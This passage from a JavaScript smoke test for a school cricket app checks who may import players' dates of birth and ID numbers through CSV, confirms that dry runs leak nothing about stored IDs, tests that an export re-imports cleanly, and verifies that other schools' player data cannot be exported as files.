      csv: "full_name,team_code,id_number\nFrom Id,1XI," + other + "\n", schoolId: HIL, commit: true });
    ok("the office's file carrying another number than his record's is refused on its line",
       swap.body?.committed === false && swap.body?.errors?.[0]?.column === "id_number"
         && /different ID number/.test(swap.body?.errors?.[0]?.message ?? ""), JSON.stringify(swap.body?.errors));
    ok("...and the number on file stands", (await idOf("From Id")) === "1104075700087");
    const sameId = await importCsv("players", office, {
      csv: "full_name,team_code,id_number\nFrom Id,1XI,1104075700087\n", schoolId: HIL, commit: true });
    ok("...while the number already on file goes through", sameId.body?.committed === true, JSON.stringify(sameId.body?.errors));
    const fill = good(`${was.slice(2, 4)}${was.slice(5, 7)}${was.slice(8, 10)}500008`);
    const filled = await importCsv("players", office, {
      csv: `full_name,team_code,id_number\nK Dlamini,U16B,${fill}\n`, schoolId: HIL, commit: true });
    ok("the office's file fills a missing number", filled.body?.committed === true && (await idOf("K Dlamini")) === fill,
       JSON.stringify(filled.body?.errors));
  }

  group("A first date that makes a boy 18 is the office's, on its tick; anyone else's line is left out (db/173)");
  {
    // Kameel, 25 Nov 2026: only the office writes a first date that makes a
    // boy 18; the import lists such lines, for the office's one tick.
    const ago = async (years) => (await q(`select to_char(sa_today() - make_interval(years => $1), 'YYYY-MM-DD') d`, [years]))[0].d;
    const adult = await ago(19), minor = await ago(15);
    const rowsOf = async (name) => (await q(
      `select c.how, c.by_office, p.id from player_born_change c join player p on p.id = c.player_id
        where p.school_id = $1 and p.full_name = $2 order by c.at`, [HIL, name]));
    const named = async (name) => (await q(`select count(*)::int n from player where school_id = $1 and full_name = $2`, [HIL, name]))[0].n;
    const director = await login("sarah@example.invalid");   // player.profile.manage, not the office

    // The director: the adult line is listed and left out, in one sentence; the rest goes in.
    const file = `full_name,team_code,born\nAdult Lineboy,1XI,${adult}\nMinor Lineboy,U15A,${minor}\n`;
    const dry = await importCsv("players", director, { csv: file, schoolId: HIL });
    // The tick is the office's (Kameel, 26 Nov 2026, Q1): the director is offered none.
    ok("the director's dry run offers him no tick for the line that makes a boy 18",
       dry.body?.adults?.count === 0 && dry.body?.adults?.tickable === false && dry.body?.needsTick === false,
       JSON.stringify(dry.body?.adults));
    ok("...and leaves it out, in one sentence, not as an error",
       dry.body?.leftOut?.length === 1 && dry.body.leftOut[0].line === 2 && dry.body.leftOut[0].column === "born"
         && dry.body.leftOut[0].message === "The school office must record this date of birth."
         && (dry.body?.errors ?? []).length === 0 && dry.body?.wouldInsert === 1, JSON.stringify(dry.body));
    const byDirector = await importCsv("players", director, { csv: file, schoolId: HIL, commit: true });
    ok("...and the commit loads the rest, and not him",
       byDirector.body?.committed === true && byDirector.body?.inserted === 1
         && (await named("Adult Lineboy")) === 0 && (await named("Minor Lineboy")) === 1, JSON.stringify(byDirector.body));
    ok("...the minor's first date recorded as the import's, not the office's",
       JSON.stringify((await rowsOf("Minor Lineboy")).map((r) => [r.how, r.by_office])) === JSON.stringify([["import", false]]));

    // The same answer whether or not an ID number carrying that date is on
    // his record: decided on the line, before the database is asked.
    await pool.query(`alter table player drop constraint if exists player_born_required`);
    const idAdult = `${adult.slice(2, 4)}${adult.slice(5, 7)}${adult.slice(8, 10)}5173081`;
    await q(`insert into player (school_id, team_code, full_name, squad_no, playing_role, born, id_number)
             values ($1, '1XI', 'Nodate Withid', 73, 'batter', null, $2), ($1, '1XI', 'Nodate Noid', 74, 'batter', null, null)`, [HIL, idAdult]);
    await pool.query(`alter table player add constraint player_born_required check (born is not null) not valid`);
    const withId = await importCsv("players", director, { csv: `full_name,team_code,born\nNodate Withid,1XI,${adult}\n`, schoolId: HIL });
    const noId = await importCsv("players", director, { csv: `full_name,team_code,born\nNodate Noid,1XI,${adult}\n`, schoolId: HIL });
    const shape = (b) => JSON.stringify({ ...b, adults: { ...b?.adults, lines: (b?.adults?.lines ?? []).map((l) => l.line) } });
    // db/176: a boy already on the roster, so the line is refused before the
    // database is asked, in the one sentence.
    const ONE = "A date of birth for a boy already on the roster is the school office's to record. Leave born blank on this line, and put no in different_boy.";
    ok("the director's report is the same whether or not an ID number is on his record",
       shape(withId.body) === shape(noId.body) && withId.body?.errors?.length === 1 && withId.body.errors[0].message === ONE,
       `${shape(withId.body)} / ${shape(noId.body)}`);
    // And a date under 18: one with an ID number on file that carries it, one
    // with a number carrying another date, one with none. A dry run of each
    // date against each boy answers the same, so a file of guesses learns
    // nothing of the number on file.
    await pool.query(`alter table player drop constraint if exists player_born_required`);
    const idMinor = `${minor.slice(2, 4)}${minor.slice(5, 7)}${minor.slice(8, 10)}5176083`;
    const minorNext = (await q(`select to_char(($1::date) + 1, 'YYYY-MM-DD') d`, [minor]))[0].d;
    const idOther = `${minorNext.slice(2, 4)}${minorNext.slice(5, 7)}${minorNext.slice(8, 10)}5176083`;
    await q(`insert into player (school_id, team_code, full_name, squad_no, playing_role, born, id_number)
             values ($1, 'U15A', 'Nodate Minorid', 76, 'batter', null, $2), ($1, 'U15A', 'Nodate Otherid', 77, 'batter', null, $3),
                    ($1, 'U15A', 'Nodate Minornoid', 78, 'batter', null, null)`, [HIL, idMinor, idOther]);
    await pool.query(`alter table player add constraint player_born_required check (born is not null) not valid`);
    const answers = [];
    for (const name of ["Nodate Minorid", "Nodate Otherid", "Nodate Minornoid"])
      for (const date of [minor, minorNext])
        answers.push(shape((await importCsv("players", director, { csv: `full_name,team_code,born\n${name},U15A,${date}\n`, schoolId: HIL })).body));
    ok("the director's dry runs of a date under 18 answer the same, whatever ID number is on his record",
       answers.every((a) => a === answers[0]) && JSON.parse(answers[0]).errors?.[0]?.message === ONE, answers.join(" / "));
    ok("...and none of them wrote his date",
       (await q(`select count(*)::int n from player where school_id = $1 and full_name like 'Nodate Mino%' and born is not null`, [HIL]))[0].n === 0
         && (await q(`select count(*)::int n from player where school_id = $1 and full_name = 'Nodate Otherid' and born is not null`, [HIL]))[0].n === 0);
    await q(`update player set born = $2 where school_id = $1 and full_name in ('Nodate Minorid', 'Nodate Minornoid')`, [HIL, minor]);
    await q(`update player set born = $2 where school_id = $1 and full_name = 'Nodate Otherid'`, [HIL, minorNext]);
    // Their dates, as the owner, so the round trip below reads two whole boys.
    await q(`update player set born = $2 where school_id = $1 and full_name in ('Nodate Withid', 'Nodate Noid')`, [HIL, adult]);

    // The office: listed, and the commit waits for its tick of that count.
    const officeFile = `full_name,team_code,born\nOffice Adultboy,1XI,${adult}\nOffice Minorboy,U15A,${minor}\n`;
    const odry = await importCsv("players", office, { csv: officeFile, schoolId: HIL });
    ok("the office's dry run lists the line and asks for its tick",
       odry.body?.adults?.count === 1 && odry.body?.needsTick === true && (odry.body?.leftOut ?? []).length === 0
         && (odry.body?.errors ?? []).length === 0, JSON.stringify(odry.body));
    const untick = await importCsv("players", office, { csv: officeFile, schoolId: HIL, commit: true });
    // The tick is the hash of the lines it was shown (RT N3): another file's commits nothing.
    const other = await importCsv("players", office, { csv: officeFile.replace("Office Adultboy", "Office Otherboy"), schoolId: HIL });
    const wrong = await importCsv("players", office, { csv: officeFile, schoolId: HIL, commit: true, adultsChecked: other.body?.adults?.hash });
    ok("...and without it, or with another count, nothing is written",
       untick.body?.committed === false && wrong.body?.committed === false
         && (await named("Office Adultboy")) === 0 && (await named("Office Minorboy")) === 0, JSON.stringify([untick.body, wrong.body]));
    const ticked = await importCsv("players", office, { csv: officeFile, schoolId: HIL, commit: true, adultsChecked: odry.body?.adults?.hash });
    ok("...and with it, the file goes in", ticked.body?.committed === true && ticked.body?.inserted === 2
       && ticked.body?.adults?.checked === true, JSON.stringify(ticked.body));
    const oadult = await rowsOf("Office Adultboy");
    ok("...recorded as the office's import, and off Coming of age",
       JSON.stringify(oadult.map((r) => [r.how, r.by_office])) === JSON.stringify([["import", true]])
         && (await q(`select player_born_confirmed($1) c`, [oadult[0]?.id]))[0]?.c === true, JSON.stringify(oadult));

    // Kameel, 26 Nov 2026 (Q1): a line making him 18 within 60 days is listed
    // for the tick too. Without it (the office's choice) the date goes in
    // unconfirmed and is on "Coming of age"; under it, it is the office's.
    const near = (await q(`select to_char(sa_today() + 30 - interval '18 years', 'YYYY-MM-DD') d`))[0].d;
    const nearFile = `full_name,team_code,born\nNear Untickboy,U19A,${near}\n`;
    const ndry = await importCsv("players", office, { csv: nearFile, schoolId: HIL });
    ok("a line making him 18 within 60 days is listed for the tick, and not required",
       ndry.body?.adults?.count === 1 && ndry.body?.adults?.lines?.[0]?.now === false && ndry.body?.needsTick === false, JSON.stringify(ndry.body?.adults));
    const nplain = await importCsv("players", office, { csv: nearFile, schoolId: HIL, commit: true });
    const nu = await rowsOf("Near Untickboy");
    ok("...without the tick, it goes in unconfirmed, and is on Coming of age",
       nplain.body?.committed === true && nu.length === 1 && nu[0].by_office === false
         && ((await api(`/api/schools/${HIL}/coming-of-age`, { token: office })).body?.rows ?? []).some((r) => r.playerId === nu[0].id),
       JSON.stringify(nu));
    const tickFile = nearFile.replace("Near Untickboy", "Near Tickboy");
    const tdry = await importCsv("players", office, { csv: tickFile, schoolId: HIL });
    const tcommit = await importCsv("players", office, { csv: tickFile, schoolId: HIL, commit: true, adultsChecked: tdry.body?.adults?.hash });
    const nt = await rowsOf("Near Tickboy");
    ok("...under the tick, it is the office's, and off Coming of age",
       tcommit.body?.committed === true && nt[0]?.by_office === true && (await q(`select player_born_confirmed($1) c`, [nt[0]?.id]))[0]?.c === true,
       JSON.stringify([tcommit.body, nt]));

    // A coach may not import at all.
    const byCoach = await importCsv("players", coach, { csv: file, schoolId: HIL, commit: true });
    ok("a coach's file writes nothing", byCoach.body?.committed !== true && (await named("Adult Lineboy")) === 0, JSON.stringify(byCoach.body));

    // A database refusal is sent by its message, never its detail, which for
    // a constraint lists the failing row.
    const bad = await importCsv("players", office, { csv: `full_name,team_code,born\nBad Sideboy,ZZ9,${minor}\n`, schoolId: HIL });
    const said = bad.body?.errors?.[0]?.message ?? "";
    ok("a constraint the file broke is reported by its name, with none of the row",
       /player_team_code_known/.test(said) && !/Failing row|Bad Sideboy|ZZ9/.test(said), said);
  }

  group("A round trip");
  {
    // The real test of a pair of tools: what comes out goes back in.
    const out = await exportCsv("players", office);
    const back = await importCsv("players", office, { csv: out, schoolId: HIL });
    // Not asserted clean — the export carries columns the import does not
    // read, and ids and computed fields among them. What matters is that the
    // NAMES round-trip and nothing is silently mangled.
    ok("the export parses as an import", back.status === 200);
    ok("...and every row is recognised", back.body?.rows > 0);
    // THE CLAIM IS THAT NOTHING DUPLICATES. Not that every row updates: this
    // walk deliberately created two boys called Twin Name above. The export
    // carries each boy's own id, and it is the id that matches them: no line
    // is matched on its name alone (Kameel, 24 Dec 2026).
    ok("...duplicating nobody", back.body?.wouldInsert === 0);
    ok("...and matching almost all of them",
       back.body?.wouldUpdate >= back.body?.rows - 2);
    ok("...with the only refusals being the twins it cannot tell apart",
       (back.body?.errors ?? []).every((e) => /cannot tell them apart/.test(e.message)));
    ok("...and by his own id each twin is matched to himself", !(back.body?.errors ?? []).some((e) => /Twin Name/.test(e.message)));
  }

  group("Another school's boys do not leave as a file (GA-I24-I25 D9, A1)");
  {
    // Every read here crosses the tenant line on a grant that CLOSES: the
    // dossier at the first ball, the passport and the scouting list when the
    // family withdraws. A file kept on a laptop closes with none of them, so
    // it would be the standing file each grant exists to prevent. Until this
    // walk the route served all five like any other read.
    const platform = await login("platform@example.invalid");
    const wesCoach = await login("coach.wes@example.invalid");
    const scout    = await login("analyst@example.invalid");   // seeded as a SCOUT
    const PILLAY = "aaaaaaaa-0000-0000-0000-000000000005";     // parent@'s son
    const MKHIZE = "bbbbbbbb-0000-0000-0000-000000000001";     // Westville 1XI
    const scorer = (await q(`select id from app_user where email='scorer@example.invalid'`))[0].id;
    const fixture = async (days, status, away = true) =>
      (await q(`insert into match (school_id, team_code, away_school_id, away_team_code, opponent,
                                   starts_at, sport, format, overs, status)
                values ($1,'1XI',$2,$3,$4, now() + make_interval(days => $5), 'cricket','T20',20,$6)
                returning id`, [HIL, away ? WES : null, away ? "1XI" : null,
                                away ? "x" : "Michaelhouse", days, status]))[0].id;
    const balls = async (matchId, n, striker, tag) => {
      for (let i = 1; i <= n; i++) {
        await q(`insert into ball_event (match_id, school_id, seq, epoch, innings, scorer_user_id, device_id,
                                         idempotency_key, client_seq, client_ts, kind, ball_type, value, striker_id)
                 values ($1,$2,$3,1,1,$4,'d',$5,$3, now(),'ball','run',1,$6)`,
                [matchId, HIL, i, scorer, `csv-${tag}-${matchId}-${i}`, striker]);
      }
    };

    // The dossier, inside its window.
    await api("/api/admin/features/opposition", { method: "POST", token: platform,
      body: { enabled: true, reason: "CSV walk: the dossier is a screen, not a file." } });
    const past = await fixture(-20, "complete");
    await balls(past, 12, MKHIZE, "opp");
    const soon = await fixture(2, "scheduled");
    const readSquad = await api(`/api/read/opposition_squad?matchId=${soon}`, { token: coach });
    ok("inside the window the coach still reads their squad on the screen",
       readSquad.status === 200 && (readSquad.body?.rows ?? []).some((r) => r.player_id === MKHIZE));
    const readCtx = await api(`/api/read/opposition_context?matchId=${soon}`, { token: coach });
    ok("...and the dossier's header", readCtx.status === 200 && readCtx.body?.rows?.[0]?.open === true);
    const logged = async () => (await q(
      `select count(*)::int c from access_log where resource in ('opposition_squad','opposition_context')`))[0].c;
    const before = await logged();
    for (const r of ["opposition_squad", "opposition_context"]) {
      const e = await exportRaw(r, coach, `?matchId=${soon}`);
      const body = await e.json().catch(() => null);
      ok(`THE EXPORT OF ${r} IS REFUSED inside the window`, e.status === 403 && body?.error === "not_exported");
      ok(`...as a refusal, not a file`, !/text\/csv/.test(e.headers.get("content-type") ?? ""));
    }
    ok("...refused before the read, so nothing was read to refuse it", (await logged()) === before);
    ok("the away coach's export is refused the same way",
       (await exportRaw("opposition_squad", wesCoach, `?matchId=${soon}`)).status === 403);
    ok("...while the screen read still files its log row against the other school",
       (await api(`/api/read/opposition_squad?matchId=${soon}`, { token: coach })).status === 200
       && (await q(`select school_id from access_log where resource='opposition_squad'
                     order by occurred_at desc limit 1`))[0]?.school_id === WES);

    // The passport, which a family opens to one named school.
    const granted = await api("/api/passport/consent", { method: "POST", token: parent,
      body: { playerId: PILLAY, schoolId: WES } });
    ok("his mother names Westville", granted.status === 200);
    ok("Westville's coach reads his passport on the screen",
       ((await api(`/api/read/passport?playerId=${PILLAY}`, { token: wesCoach })).body?.rows ?? []).length > 0);
    // REACH R-B, db/115 (Kameel, 16 Oct 2026: "office only"): the consent
    // row is the family's and the named school's office's; Westville's coach
    // reads the passport above and not the consent. The export refusal is
    // asked of the office, who holds the rows, and of the coach as before.
    ok("...and its office the consent naming them",
       ((await api("/api/read/passport_consents", { token: wesAdmin })).body?.rows ?? []).length === 1);
    ok("...which the coach does not read",
       ((await api("/api/read/passport_consents", { token: wesCoach })).body?.rows ?? []).length === 0);
    ok("THE PASSPORT DOES NOT LEAVE AS A FILE",
       (await exportRaw("passport", wesCoach, `?playerId=${PILLAY}`)).status === 403);
    ok("...nor the list of consents naming another school's boys",
       (await exportRaw("passport_consents", wesAdmin)).status === 403
       && (await exportRaw("passport_consents", wesCoach)).status === 403);
    // It carries his coach's ratings, which do not leave as a file from the
    // Skills screen either (AH-D4): the same rule by the other door.
    ok("...nor at his own school, where it carries his ratings",
       (await exportRaw("passport", coach, `?playerId=${PILLAY}`)).status === 403);

    // The scouting list: a family's consent, withdrawn at any time.
    ok("the scouting list does not leave as a file", (await exportRaw("scouting_candidates", scout)).status === 403);

    // Nothing else moved: the roster still exports.
    ok("the office's roster still exports", (await exportRaw("players", office)).status === 200);
    ok("...and the coach's own", (await exportRaw("players", coach)).status === 200);
    await api("/api/admin/features/opposition", { method: "POST", token: platform,
      body: { enabled: false, reason: "CSV walk done." } });
  }

} catch (e) {
  fail++; console.log("\n  ✗ threw:", e.message);
  if (serverErr.length) console.log(serverErr.join("").slice(-2000));
} finally {
  await pool.end().catch(() => {});
  server.kill();
  console.log("\n" + "─".repeat(52));
  console.log(`CSV SMOKE: ${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
}
